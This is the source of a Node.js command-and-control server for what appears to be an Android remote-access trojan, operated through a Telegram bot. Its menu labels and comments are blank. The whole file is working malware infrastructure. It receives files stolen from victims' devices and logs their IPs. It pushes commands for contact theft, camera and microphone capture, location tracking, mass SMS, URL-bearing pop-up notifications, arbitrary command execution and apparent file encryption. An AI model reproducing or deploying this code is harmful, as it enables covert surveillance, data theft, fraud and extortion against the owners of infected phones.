// ============================================================
//        
//     
// ============================================================

const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const telegramBot = require('node-telegram-bot-api');
const https = require('https');
const multer = require('multer');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const io = new Server(server);
const uploader = multer();

// ============================================================
//     data.json
// ============================================================
const data = JSON.parse(fs.readFileSync('./data.json', 'utf8'));
const bot = new telegramBot(data.token, {
    polling: true,
    request: {}
});

// ============================================================
//  
// ============================================================
const appData = new Map(); //   
const actions = [
    '  ',
    '   ',
    '  ',
    '  ',
    '    ',
    '    ',
    '  ',
    '  ',
    '  ',
    '  ',
    '   ',
    '  ',
    '  ',
    '   ',
    '   ',
    '  ',
    '  ',
    '   ',
    '   ',
    '   ',
    '   ',
    '  ',
];

// ============================================================
//   (Upload)
// ============================================================
app.post('/upload', uploader.single('file'), (req, res) => {
    const fileName = req.file.originalname;
    const senderName = req.headers['user-agent'];
    
    bot.sendDocument(data.id, req.file.buffer, {
        caption: '<b>    → ' + senderName + '</b>',
        parse_mode: 'HTML'
    }, {
        filename: fileName,
        contentType: 'application/octet-stream'
    });
    
    res.send('   ');
});

// ============================================================
//  
// ============================================================
app.get('/start', (req, res) => {
    res.send(data.token);
});

// ============================================================
//  Socket.IO
// ============================================================
io.on('connection', (socket) => {
    let deviceId = socket.handshake.headers['user-agent'] + '-' + io.sockets.sockets.size || '  ';
    let deviceModel = socket.handshake.headers['user-agent'] || '  ';
    let deviceIp = socket.handshake.headers['x-forwarded-for'] || socket.handshake.address || '  ';
    
    socket.deviceId = deviceId;
    socket.deviceModel = deviceModel;
    socket.ip = deviceIp;
    
    //    
    let welcomeMsg = '<b>  </b>\n\n' +
        ' : ' + deviceId + '\n' +
        ' : ' + deviceModel + '\n' +
        ' : ' + deviceIp + '\n' +
        ' : ' + socket.handshake.headers['user-agent'] + '\n\n';
    
    bot.sendMessage(data.id, welcomeMsg, { parse_mode: 'HTML' });
    
    //   
    socket.on('disconnect', () => {
        let disconnectMsg = '   \n\n' +
            ' : ' + deviceId + '\n' +
            ' : ' + deviceModel + '\n' +
            ' : ' + deviceIp + '\n' +
            ' : ' + socket.handshake.headers['user-agent'] + '\n\n';
        
        bot.sendMessage(data.id, disconnectMsg, { parse_mode: 'HTML' });
    });
    
    //    
    socket.on('commend', (data) => {
        bot.sendMessage(data.id, '  ' + deviceId + ' : ' + data, { parse_mode: 'HTML' });
    });
});

// ============================================================
//   
// ============================================================
bot.on('message', (msg) => {
    const text = msg.text;
    const chatId = msg.chat.id;
    
    // ============================================================
    //  /start
    // ============================================================
    if (text === '/start') {
        bot.sendMessage(data.id, 
            '<b>      V3 </b>\n\n' +
            '   \n' +
            '     \n' +
            '        \n' +
            '   \n' +
            '  → \n' +
            '         \n' +
            '   \n' +
            '    \n' +
            '   \n' +
            '   \n' +
            '        \n' +
            '  \n' +
            '   \n' +
            '   \n' +
            '  \n' +
            '    \n' +
            '    \n' +
            '  \n' +
            '   \n' +
            '  \n' +
            '  \n' +
            '  \n' +
            '   \n' +
            '  \n' +
            '  \n' +
            '  sms \n' +
            '  \n' +
            '   \n' +
            '    ',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['   ', '  '],
                        ['    ']
                    ],
                    resize_keyboard: true
                }
            }
        );
        return;
    }
    
    // ============================================================
    //    
    // ============================================================
    if (appData.get('currentAction') === 'selectTarget') {
        let target = msg.text;
        let currentTarget = appData.get('currentTarget');
        
        //     
        if (currentTarget == 'all') {
            io.sockets.emit('commend', {
                request: 'execute',
                extras: [{ key: 'command', value: target }]
            });
        } else {
            io.to(currentTarget).emit('commend', {
                request: 'execute',
                extras: [{ key: 'command', value: target }]
            });
        }
        
        appData.delete('currentAction');
        appData.delete('currentTarget');
        
        bot.sendMessage(data.id,
            '<b>    ,       ...\n\n     </b>\n\n',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['   ', '  '],
                        ['    ']
                    ],
                    resize_keyboard: true
                }
            }
        );
        return;
    }
    
    // ============================================================
    //     
    // ============================================================
    if (appData.get('currentAction') === 'textToAllContacts') {
        let smsText = msg.text;
        appData.set('smsText', smsText);
        appData.set('currentAction', 'smsToAllContacts');
        
        bot.sendMessage(data.id,
            '<b>           </b>\n\n',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['  ']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            }
        );
        return;
    }
    
    // ============================================================
    //    SMS
    // ============================================================
    if (appData.get('currentAction') === 'smsToAllContacts') {
        let phoneNumber = msg.text;
        let smsText = appData.get('smsText');
        let currentTarget = appData.get('currentTarget');
        
        if (currentTarget == 'all') {
            io.sockets.emit('commend', {
                request: 'sendSms',
                extras: [
                    { key: 'smsText', value: smsText },
                    { key: 'smsNumber', value: phoneNumber }
                ]
            });
        } else {
            io.to(currentTarget).emit('commend', {
                request: 'sendSms',
                extras: [
                    { key: 'smsText', value: smsText },
                    { key: 'smsNumber', value: phoneNumber }
                ]
            });
        }
        
        appData.delete('currentTarget');
        appData.delete('currentAction');
        appData.delete('smsText');
        
        bot.sendMessage(data.id,
            '    ',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['   ', '  '],
                        ['    ']
                    ],
                    resize_keyboard: true
                }
            }
        );
        return;
    }
    
    // ============================================================
    //     (Pop Notification)
    // ============================================================
    if (appData.get('currentAction') === 'popNotification') {
        let notificationText = msg.text;
        let target = appData.get('currentTarget');
        let url = appData.get('url');
        
        if (target == 'all') {
            io.sockets.emit('commend', {
                request: 'popNotification',
                extras: [
                    { key: 'notificationText', value: notificationText },
                    { key: 'url', value: url }
                ]
            });
        } else {
            io.to(target).emit('commend', {
                request: 'popNotification',
                extras: [
                    { key: 'notificationText', value: notificationText },
                    { key: 'url', value: url }
                ]
            });
        }
        
        appData.delete('currentTarget');
        appData.delete('currentAction');
        appData.delete('url');
        
        bot.sendMessage(data.id,
            '    ',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['   ', '  '],
                        ['    ']
                    ],
                    resize_keyboard: true
                }
            }
        );
        return;
    }
    
    // ============================================================
    //    
    // ============================================================
    if (text === '   ') {
        if (io.sockets.sockets.size === 0) {
            bot.sendMessage(data.id,
                '<b>     </b>\n\n',
                { parse_mode: 'HTML' }
            );
        } else {
            let devicesList = '<b>   : ' + io.sockets.sockets.size + '</b>\n\n';
            let counter = 1;
            
            io.sockets.sockets.forEach((socket, id) => {
                devicesList += '<b> ' + counter + '</b>\n' +
                    ' : ' + socket.deviceId + '\n' +
                    ' : ' + socket.deviceModel + '\n' +
                    ' : ' + socket.ip + '\n' +
                    ' : ' + socket.handshake.headers['user-agent'] + '\n\n';
                counter++;
            });
            
            bot.sendMessage(data.id, devicesList, { parse_mode: 'HTML' });
        }
        return;
    }
    
    // ============================================================
    //   
    // ============================================================
    if (text === '  ') {
        if (io.sockets.sockets.size === 0) {
            bot.sendMessage(data.id,
                '<b>     </b>\n\n',
                { parse_mode: 'HTML' }
            );
        } else {
            let targets = [];
            io.sockets.sockets.forEach((socket) => {
                targets.push([socket.deviceId]);
            });
            
            targets.push(['  ']);
            targets.push(['    ']);
            
            bot.sendMessage(data.id,
                '          ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: targets,
                        resize_keyboard: true,
                        one_time_keyboard: true
                    }
                }
            );
        }
        return;
    }
    
    // ============================================================
    //    
    // ============================================================
    if (msg.text === '    ') {
        bot.sendMessage(data.id,
            '   ',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['  ', '   '],
                        ['  ', '    '],
                        ['    ', '  '],
                        ['  ', '  '],
                        ['  ', '   '],
                        ['   ', '    '],
                        ['  ', '  '],
                        ['   ', '  '],
                        ['   ', '   '],
                        ['  ', '   '],
                        ['   ', '  '],
                        ['  '],
                        ['   ']
                    ],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            }
        );
        return;
    }
    
    // ============================================================
    //      
    // ============================================================
    if (text === '          ') {
        //    
        let devices = [];
        io.sockets.sockets.forEach((socket) => {
            devices.push([socket.deviceId]);
        });
        devices.push(['  ']);
        devices.push(['    ']);
        
        bot.sendMessage(data.id,
            '          ',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: devices,
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            }
        );
        return;
    }
    
    // ============================================================
    //   (Actions)
    // ============================================================
    if (actions.includes(msg.text)) {
        let currentTarget = appData.get('currentTarget');
        
        // ---   ---
        if (msg.text === '  ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'contacts', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'contacts', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'contacts', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'contacts', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'camera', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'camera', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['    ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---     ---
        if (msg.text === '    ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'main-camera', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'main-camera', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---     ---
        if (msg.text === '    ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'selfie-camera', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'selfie-camera', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'vibrate', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'vibrate', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            appData.set('currentAction', 'microphoneDuration');
            bot.sendMessage(data.id,
                '<b>         </b>\n\n',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [['  ']],
                        resize_keyboard: true,
                        one_time_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            appData.set('currentAction', 'location');
            bot.sendMessage(data.id,
                '<b>        </b>\n\n',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [['  ']],
                        resize_keyboard: true,
                        one_time_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'apps', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'apps', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'encrypt', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'encrypt', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'decrypt', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'decrypt', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---     ---
        if (msg.text === '    ') {
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            appData.set('currentAction', 'fileManager');
            bot.sendMessage(data.id,
                '<b>           </b>\n\n',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [['  ']],
                        resize_keyboard: true,
                        one_time_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            appData.set('currentAction', 'popNotification');
            bot.sendMessage(data.id,
                '<b>        </b>\n\n',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [['  ']],
                        resize_keyboard: true,
                        one_time_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'sound-on', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'sound-on', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            if (currentTarget == 'all') {
                io.sockets.emit('commend', { request: 'sound-off', extras: [] });
            } else {
                io.to(currentTarget).emit('commend', { request: 'sound-off', extras: [] });
            }
            appData.delete('currentTarget');
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            appData.set('currentAction', 'textToAllContacts');
            bot.sendMessage(data.id,
                '<b>           </b>\n\n',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [['  ']],
                        resize_keyboard: true,
                        one_time_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---   ---
        if (msg.text === '  ') {
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ---    ---
        if (msg.text === '   ') {
            bot.sendMessage(data.id,
                '    ',
                {
                    parse_mode: 'HTML',
                    reply_markup: {
                        keyboard: [
                            ['   ', '  '],
                            ['    ']
                        ],
                        resize_keyboard: true
                    }
                }
            );
            return;
        }
        
        // ============================================================
        //     ( )
        // ============================================================
        io.sockets.sockets.forEach((socket, id) => {
            if (msg.text === socket.deviceId) {
                appData.set('currentTarget', id);
                
                bot.sendMessage(data.id,
                    '<b> ' + socket.deviceId + '</b>\n\n' +
                    '        ',
                    {
                        parse_mode: 'HTML',
                        reply_markup: {
                            keyboard: [
                                ['   ', '  '],
                                ['  ', '    '],
                                ['    ', '  '],
                                ['  ', '  '],
                                ['  ', '   '],
                                ['   ', '    '],
                                ['  ', '  '],
                                ['   ', '  '],
                                ['   ', '   '],
                                ['  ', '   '],
                                ['   ', '  '],
                                ['  '],
                                ['   ']
                            ],
                            resize_keyboard: true,
                            one_time_keyboard: true
                        }
                    }
                );
            }
        });
        return;
    }
    
    // ============================================================
    //    
    // ============================================================
    if (msg.text == '  ') {
        appData.set('currentTarget', 'all');
        
        bot.sendMessage(data.id,
            '<b>        </b>\n\n',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['  ', '   '],
                        ['  ', '    '],
                        ['    ', '  '],
                        ['  ', '  '],
                        ['  ', '   '],
                        ['   ', '    '],
                        ['  ', '  '],
                        ['   ', '  '],
                        ['   ', '   '],
                        ['  ', '   '],
                        ['   ', '  '],
                        ['  '],
                        ['   ']
                    ],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            }
        );
        return;
    }
    
    // ============================================================
    //     ()
    // ============================================================
    if (msg.text === '    ') {
        bot.sendMessage(data.id,
            '   ',
            {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['  ', '   '],
                        ['  ', '    '],
                        ['    ', '  '],
                        ['  ', '  '],
                        ['  ', '   '],
                        ['   ', '    '],
                        ['  ', '  '],
                        ['   ', '  '],
                        ['   ', '   '],
                        ['  ', '   '],
                        ['   ', '  '],
                        ['  '],
                        ['   ']
                    ],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            }
        );
        return;
    }
});

// ============================================================
//  Ping   5 
// ============================================================
setInterval(() => {
    io.sockets.sockets.forEach((socket, id) => {
        io.to(id).emit('ping', {});
    });
}, 5000);

// ============================================================
//   HTTPS     (Keep Alive)
// ============================================================
setInterval(() => {
    https.get(data.url, (res) => {})
        .on('error', (err) => {});
}, 300000); //  5 

// ============================================================
//  
// ============================================================
const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log('listening on port 3000');
});